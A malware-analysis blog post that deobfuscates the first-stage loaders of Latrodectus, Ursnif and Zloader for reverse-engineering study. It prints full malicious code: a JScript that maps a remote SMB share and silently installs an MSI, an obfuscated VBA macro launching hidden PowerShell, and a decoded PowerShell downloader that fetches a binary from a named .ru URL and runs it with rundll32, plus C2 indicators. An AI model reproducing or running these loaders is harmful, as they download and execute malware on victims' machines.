---
title: "First Stage Loaders deep dive [Latrodectus, Zloader, Ursnif]"
description: "A deep dive analysis into different first stage loaders"
publishDate: "2026-01-25T12:00:00+02:00"
tags: ["Malware Analysis"]
---

## Overview 
In this post, we'll take a closer look at the first-stage loaders,
I'll go through how each loader was built, and try and decode each one of them and see how they load the next stage. Along the way, we'll look at some of the techniques used to hide their behavior and make analysis harder.<br>
The goal is to understand how they work  and to get a better idea of how these loaders operate from a reverse engineering perspective.<br>
in this post, i'll be covering `Latrodectus`, `Zloader`, and `Ursnif`.

Typically that's what the Infection Chain looks in most cases, the first stage usually delivered through malicious docs, pdfs, spreadsheets or as in `Latrodectus` a js script and etc.. and thats what we'll be facusing on. 
![image](/assets/images/stagers/diagram.png)


| Sample | Hash |
|:---|:---|
| Latrodectus | `4ff60df7d165862e652f73752eb98cf92202a2d748b055ff1f99d4172fa4c92f` |
| Zloader | `7a5f625dde2a180caaf0f0b9b0fb0d0388a30ca07ac13102a8257070ccf62fcc` |
| Ursnif | `580776d602e2edd816472ca7b9f651740d24313477598c88cc8b9a04a1016394` |


### Latrodectus 
Let's start with Latrodectus, a malware loader first spotted in late 2023.<br>
Its main job is to download and execute additional payloads, making it an interesting sample to look at.<br>
We'll start by looking at its javascript first stage loader and try to deobfuscate and see what it does.


**Latrodectus Execution Flow**
```
[Malicious JS] -> [WSH] -> [JScript Engine] -> [Read File] -> [Extract Code] -> [Execute] -> [Download MSI] -> [Latrodectus DLL]
```


The Latrodectus first stage loader was a js script, i'm not a js developer, but from the first sight, it seemed like it was heavly obfuscated, but it was much easier than it looked.<br>
If we looked closely, we can see that there's some lines started with `//` -which are comments- making it more difficult to be analyzed and others start with `////` and there was valid code that was present in between..
![image](/assets/images/stagers/latrodectus1.PNG)

Using sublime and regex, i managed to delete all the lines that start with `//` and it was all clear.<br>
![image](/assets/images/stagers/latrodectus2.PNG)
The malware then looks for lines that start with ”////” string, puts them into a buffer and executes them as a JS function.

```javascript

var network = new ActiveXObject("WScript.Network");
var wmi = GetObject("winmgmts:\\\\.\\root\\cimv2");
var attempt = 0;
var connected = false;
var driveLetter, letter;

function isDriveMapped(letter) {
    var drives = network.EnumNetworkDrives();
    for (var i = 0; i < drives.length; i += 2) {
        if (drives.Item(i) === letter) {
            return true;
        }
    }
    return false;
}

for (driveLetter = 90; driveLetter >= 65 && !connected; driveLetter--) {
    letter = String.fromCharCode(driveLetter) + ":";
    if (!isDriveMapped(letter)) {
        try {
            network.MapNetworkDrive(letter, "\\\\95.164.3.171@80\\share\\");
            connected = true;
            break;
        } catch (e) {
            attempt++;
        }
    }
}

if (!connected && attempt > 5) {
    var command = 'net use ' + letter + ' \\\\95.164.3.171@80\\share\\ /persistent:no';
    wmi.Get("Win32_Process").Create(command, null, null, null);

    var startTime = new Date();
    while (new Date() - startTime < 3000) {} 

    connected = isDriveMapped(letter);
}

if (connected) {
    var installCommand = 'msiexec.exe /i \\\\95.164.3.171@80\\share\\cisa.msi /qn';
    wmi.Get("Win32_Process").Create(installCommand, null, null, null);

    try {
        network.RemoveNetworkDrive(letter, true, true);
    } catch (e) {
        
    }
} else {
    WScript.Echo("Failed.");
}


var fsObj = new ActiveXObject("Scripting.FileSystemObject");
var selfPath = WScript.ScriptFullName;

try {
    if (fsObj.FileExists(selfPath)) {
        var selfFile = fsObj.OpenTextFile(selfPath, 1);
        var codeToExecute = "";
        while (!selfFile.AtEndOfStream) {
            var currentLine = selfFile.ReadLine();
            if (currentLine.indexOf("") === 0) {
                codeToExecute += currentLine.substring(4) + "\n";
            }
        }
        selfFile.Close();

        if (codeToExecute) {
            var executeFunction = new Function(codeToExecute); 
            executeFunction();
        }
    }
} catch (error) {

}

```

After the deobfuscation, it was all clear. we can see there are many network IOC's, first it Initializes Windows Objects, `WScript.Network` to manage network drives and `WMI` to execute Windows processes.<br>


then, it searches for an available drive letter and connects to a Remote Network Share and attempts to map the selected drive letter to a remote `SMB` share hosted at `95.164.3.171`,<br>
and silently Installs an `MSI` File `msiexec.exe /i cisa.msi /qn`.<br>
in short, the script attempts to connect to a remote network share, silently launch an MSI installer. as i metntioned earlier at its execution Flow.



### Ursnif
Ursnif was a Windows banking trojan and information stealer designed to capture financial data, credentials, and system information,
the sample we have was delivered through a doc file with macro and vb and ps script embaded that was responsible later for downloading the next stage.

as we discussed earlier, this kind of techniques are very common  when delivering malwares, here's showcase diagram i made that demonistrates the process
![image](/assets/images/stagers/diagram2.png)
The process starts when the victim opens the Malicious Word Document. the document contains an obfuscated macro that is executed using AutoOpen(), that automatically runs when the document is opened -of curse if the macros were enabled, tricking the user to enable them.

It was a typical doc file, trying to trick the user into enabling the macros. Using `oletools` I managed to extract the malicious VBA Macro.

The same thing in Latrodectus was here, you can see here there are alot of these line that contain `= Array(values..)`, as was in Latrodectus, this is just an obfuscation to make it more complex to analyse. 
![image](/assets/images/stagers/ursnif1.PNG)
and in between these lines, there were the valid code, also went a head using sublime regex and removed any line contains `= Array(values..)`, and i was left with this VB code here:

<details>
  <summary>Click to expand code</summary>

  <pre><code>
    Sub xdfmddsgfxwcrvujvxgadb()
    fpoaslts
    End Sub
    Sub sldjszmiugkekensd()
    aaudhugqf
    End Sub
    Function fexmqrdlstgschhgr()
    ryhzajwu
    End Function
    Function jppypdd()
    tbycwj
    End Function
    Function loyiunhfklkivaepf()
    iwivwfmu
    End Function
    Function pniqhbzqa()
    irsnpmtsy
    End Function
    Sub xjuboskadnppje()
    yttthpifd
    End Sub
    Function tdpwxilrfhcpcqmcvszmy()
    ehyvrk
    End Function
    Function oivgkfpseutnrcfcpoy()
    xcwvcly
    End Function
    Sub fzcmxfkfkxlzd_GotFocus()
    ogadjbdlgduu
    End Sub
    Sub ebfiw()
    sjfmglom
    End Sub
    Sub qkhwmwbiuqhntemsksxlkhfpj()
    lmxtvkfe
    End Sub
    Function bgjszadaaw()
    hluoqfbq
    End Function
    Function mkufzhsdpizkmub()
    zbefxhy
    End Function
    Function stqelryoczysihnl()
    dsybexqw
    End Function
    Function wefmjumqodumbmxkqkdynqh()
    tlnrunute
    End Function
    Sub ogadjbdlgduu()
    If (3 + 3 + ThisDocument.Application.InchesToPoints(3 + 3)) Then
    Set gfwzhdiqklctbdgwxtlrwyfv = ActiveDocument
    jnmquwwy = gfwzhdiqklctbdgwxtlrwyfv.InlineShapes(1).AlternativeText
    xxtytqommjogvbx = uxfajgqc(Array(13, 1, 34, 35, 30, 64, 32, 35, 19, 19, 87, 35, 8, 35), jnmquwwy)
    fcvhjrsmilyq = uxfajgqc(Array(105, 59, 1, 13, 118, 105, 35, 8, 35, 9, 118, 73, 15, 13, 6, 64, 64, 118, 105, 34, 5, 59, 118, 32, 5, 7, 7, 35, 59, 118, 105, 59, 1, 59, 5, 118, 105, 35, 118), jnmquwwy)
    ywkkujfenopw = uxfajgqc(Array(324, 192, 368, 376, 5, 59, 7, 1, 34, 64, 368, 384, 15, 64, 10, 35, 18, 346, 277), jnmquwwy)
    srnwrufymp = Me.InlineShapes(3).AlternativeText & Me.InlineShapes(2).AlternativeText
    kaurirh = Null
    Set getobj = GetObject(uxfajgqc(Array(59, 35, 34, 192, 201, 213, 226, 239, 246, 253, 213, 262, 277, 105, 284, 291, 239, 300, 105, 309, 309, 324, 284, 105, 239, 334, 334, 277, 105, 246, 246, 239, 246, 324, 213, 246, 239, 300, 284, 346, 213, 356), jnmquwwy)).Item()
    Set getobjtwo = getobj.Document.Application
    getobjtwo.ShellExecute xxtytqommjogvbx, fcvhjrsmilyq & srnwrufymp, ywkkujfenopw, kaurirh, 0 * 2049
    Else
    Exit Sub
    End If
    End Sub
    Function uxfajgqc(tdlbynwtdr, qgqhqqyefjb)
    ghxavhe = ""
    For Each ejvdczkh In tdlbynwtdr
    tfuyttxqn = 8 + 5 + 8 - 8 + 1 + 8 + 5 + 9 - 1 - 5 + 5 + 4 + 8 - 6 + 9 + 3 - 2 - 2 - 3 - 4 + 4 + 5 - 0 + 8 + 5
    tsnzhvvtre = ""
    tblijsatoxz = tsnzhvvtre & StrConv(qgqhqqyefjb, tfuyttxqn) & tsnzhvvtre
    hkvzct = 5 + 5 + 9 - 7 - 5 - 0 + 1 - 8
    ewyhd = tsnzhvvtre & Chr(hkvzct) & tsnzhvvtre
    tuwtrhxeu = ejvdczkh - (8 - 5 + 8 - 5 - 2 - 1 - 2)
    stggh = tsnzhvvtre & Split(tblijsatoxz, ewyhd)(tuwtrhxeu) & tsnzhvvtre
    ghxavhe = ghxavhe & stggh
    Next ejvdczkh
    uxfajgqc = ghxavhe
    End Function
    Sub veooczac()
    quafgisln
    End Sub
    Function ylzybkx()
    roqlcec
    End Function
    Sub rrjtbzkoka()
    lisgrg
    End Sub
    Function jjozozqqvszcgxl()
    roqpfjzrl
    End Function
    Sub cfcizawcucqozqivmbfouvp()
    nsagqhjp
    End Sub
    Sub bosve()
    fcprmjxr
    End Sub
    Sub dvgcqfpaasqcqudoii()
    opbipxv
    End Sub
    Sub mjsnlez()
    mbbbrsvw
    End Sub
    Sub hjyouihtfltkzsxtrqsyns()
    eiapwd
    End Sub
  </code></pre>
</details>


It was heavily obfuscated, but we can see more things clearly (sort of xd).
The best way is using a debugger for analyzing these sort of obfuscated VB scripts, but i went quickly  and statically analyzed it..

```vb
Sub ogadjbdlgduu()

    If (3 + 3 + ThisDocument.Application.InchesToPoints(3 + 3)) Then

        Set gfwzhdiqklctbdgwxtlrwyfv = ActiveDocument

        jnmquwwy = gfwzhdiqklctbdgwxtlrwyfv.InlineShapes(1).AlternativeText

        xxtytqommjogvbx = uxfajgqc(Array(...), jnmquwwy)

        fcvhjrsmilyq = uxfajgqc(Array(...), jnmquwwy)

        ywkkujfenopw = uxfajgqc(Array(...), jnmquwwy)

        srnwrufymp = Me.InlineShapes(3).AlternativeText & Me.InlineShapes(2).AlternativeText

        kaurirh = Null

        Set getobj = GetObject(...).Item()

        Set getobjtwo = getobj.Document.Application

        getobjtwo.ShellExecute xxtytqommjogvbx, fcvhjrsmilyq & srnwrufymp, ywkkujfenopw, kaurirh, 0 * 2049

    Else
        Exit Sub
    End If

End Sub
```

The `ogadjbdlgduu()` subroutine is the main execution routine of the malicious VBA macro. Its primary purpose is to extract hidden data from image metadata, decode the extracted strings, reconstruct the execution parameters, and launch an external process using `ShellExecute()`.

```vb
Function uxfajgqc(tdlbynwtdr, qgqhqqyefjb)

    ghxavhe = ""

    For Each ejvdczkh In tdlbynwtdr

        tfuyttxqn = 8 + 5 + 8 - 8 + 1 + 8 + 5 + 9 - 1 - 5 + 5 + 4 + 8 - 6 + 9 + 3 - 2 - 2 - 3 - 4 + 4 + 5 - 0 + 8 + 5

        tblijsatoxz = StrConv(qgqhqqyefjb, tfuyttxqn)

        hkvzct = 5 + 5 + 9 - 7 - 5 - 0 + 1 - 8

        ewyhd = Chr(hkvzct)

        tuwtrhxeu = ejvdczkh - (8 - 5 + 8 - 5 - 2 - 1 - 2)

        stggh = Split(tblijsatoxz, ewyhd)(tuwtrhxeu)

        ghxavhe = ghxavhe & stggh

    Next ejvdczkh

    uxfajgqc = ghxavhe

End Function
```
The function `uxfajgqc()` uses an array of numbers as indexes to extract specific segments from hidden text, then concatenates them to reconstruct the original string.
Its purpose is to deobfuscate hidden execution parameters used by the main macro. im not going to go over how it does that or try and figure that out, the easiest way is using some sort of a vb debugger, im going to be using Microsoft Visual Basic Editor.

I went a head and put a bp on `ShellExecute` before it was executed, and printed its arguments `xxtytqommjogvbx, fcvhjrsmilyq & srnwrufymp, ywkkujfenopw, kaurirh, 0 * 2049`
![image](/assets/images/stagers/ursnif2.PNG)
and there were some powershell stuff with base64 decoded string.
```
print xxtytqommjogvbx
powershell.exe

print fcvhjrsmilyq
-nop -exec bypass -win hidden -noni -e 

print ywkkujfenopw
C:\Windows\System32

```

I went ahead and decoded it using cybershef, and it was obviously a powershell script: 
<details>
  <summary>Click to expand code</summary>

  <pre><code>
    $wwpspd="udkfwqunqvryfbn";
    $ucuagokgahuydv = "ujfnrhzvpittgwsj";
    $xufeuge="rsjyqnwqavjd";
    function lzbvrodflggxwxvygss{
    $scqpnrjtbmmthci="mzgoijpunjjh";
    $grzcralqwqbhqny="obaxkhnmlwryuqvpcs";
    $trthrpbbpsi="mfkghladxmqakvyj";
    $pevrdacqzmhx="rueqfybj";
    $rmqfw="twistt";
    $voenzfolkcwvzmg="xvxpzdoetpnjrdlm";
    $enulxmbyrw="dvfxhiyyupppmyabp";
    }
    $wixpitayx=$env:userprofile+"\"+$ucuagokgahuydv+".bin";
    $rvseongfz="zuagbncjcglrfttjp";
    $plyfrhhfo="http://to4karu.ru/ukhseigfuhasfoiuewgfuyasdfasuydfbu.bin";
    $kgicpmct="rdeum";
    $ojkmzynwovgg = $gkpjxjharr;
    $ztnpjokcm="wrwwqzc";
    $bxvyobcvj=18;For ($wwuctdrmmin=0; $wwuctdrmmin -le 27; $wwuctdrmmin++) {$bxvyobcvj= (34 * $wwuctdrmmin)}
    Function dwnld{
    $kzemblhbliy="lgeldgwjn";
    While ($ojkmzynwovgg -eq $gkpjxjharr) {
    $aculprye="crgebbqgm";
    try{
    $isgvastnb="qkzlvqtkatldoyg";
    $qkwncmsn=&("new-object") net.webclient;
    $jnvfkuymupta="uoadduxrna";
    $qkwncmsn."DownloadFile"($plyfrhhfo, $wixpitayx);
    $vuqseirrjtc="eihl";
    If ((.("Get-Item") $wixpitayx)."length" -ge 99463) {
    $skmftauh="fqomk";
    $ojkmzynwovgg = $cayxwvzhz;
    $wgixolhf="tvlbsgxqcf";
    Start-Process -FilePath "rundll32.exe" -Args "$wixpitayx, DllRegisterServer";
    $ujfiwsolxm="wdrbwwlujsixm";
    delf;
    $zifjrsg="lyoglkuyory";
    exit;
    $ytvomvpirmqyqoh="cprpionl";
    }
    $mzcth="ytscrjylybey";
    }catch{
    $foliwrvts="gdajmuyamxqixpkat";
    }
    $pcbsy="mcurr";
    sleep -s 5;
    $onttuyzei="vsyvr";
    }}$kcusuz=18;For ($lyvqindj=0; $lyvqindj -le 100; $lyvqindj++) {$kcusuz= (23 * $lyvqindj)}
    Function delf{
    $aqafpot="xhhwqvtgrqm";
    try{
    $nvqtdgzmi="iacnukhv";
    sleep -s 10;
    $kgrfsdm="xkonnzvpbtjpuaodi";
    Remove-Item -ErrorAction Stop -Path $wixpitayx;
    $papjwoja="pxvhpcnplii";
    }catch{
    $aoiwnnlgwypu="zkurirdfxb";
    delf;
    $nzhnlxsodd="pssysilrl";
    }}dwnld;
    $eemfgtbxlfcytl="tgkvqy";

  </code></pre>
</details>

We can see here alot of ioc's, it downloads a Binary from a remote server `http://to4karu.ru/ukhseigfuhasfoiuewgfuyasdfasuydfbu.bin`, executes it using rundll32.exe, and then attempts to delete the downloaded file

### Zloader
Now the infamous Zloader, also very typical, trying to trick the user into enabling macros.. but the thaing here, there were no visible macros within the document, 
and there were only one sheet. 
![image](/assets/images/stagers/zloader1.png)

Even though oletools says otherwise.. not very typical i guess.. i don't know it that was even possible at all.   
![image](/assets/images/stagers/zloader2.PNG)
![image](/assets/images/stagers/zloader7.PNG)

In such cases, usually there are code or instructions within the sheet cells, i've came across a method to try and view all of it.
![image](/assets/images/stagers/zloader4.PNG)
I tried searching for any networking ioc's since it was using `URLDownloadToFileA`, but there were none, since we know that it's loading some dll using rundll32.dll. 
![image](/assets/images/stagers/zloader5.PNG)
So i went ahead and searched for it in the entire workbook, put an `=HALT()` instruction before it was executed, and tried and searched again for any http string..
![image](/assets/images/stagers/zloader6.PNG)
ِnd there was it reaching for the c2 `http://wmwifbajxxbcxmucxmlc.com` in order to fetch the dll it'll be loading..

That's it for this analysis. There's still a lot more to explore in these samples, especially when it comes to their later stages, but I'll leave that for later.

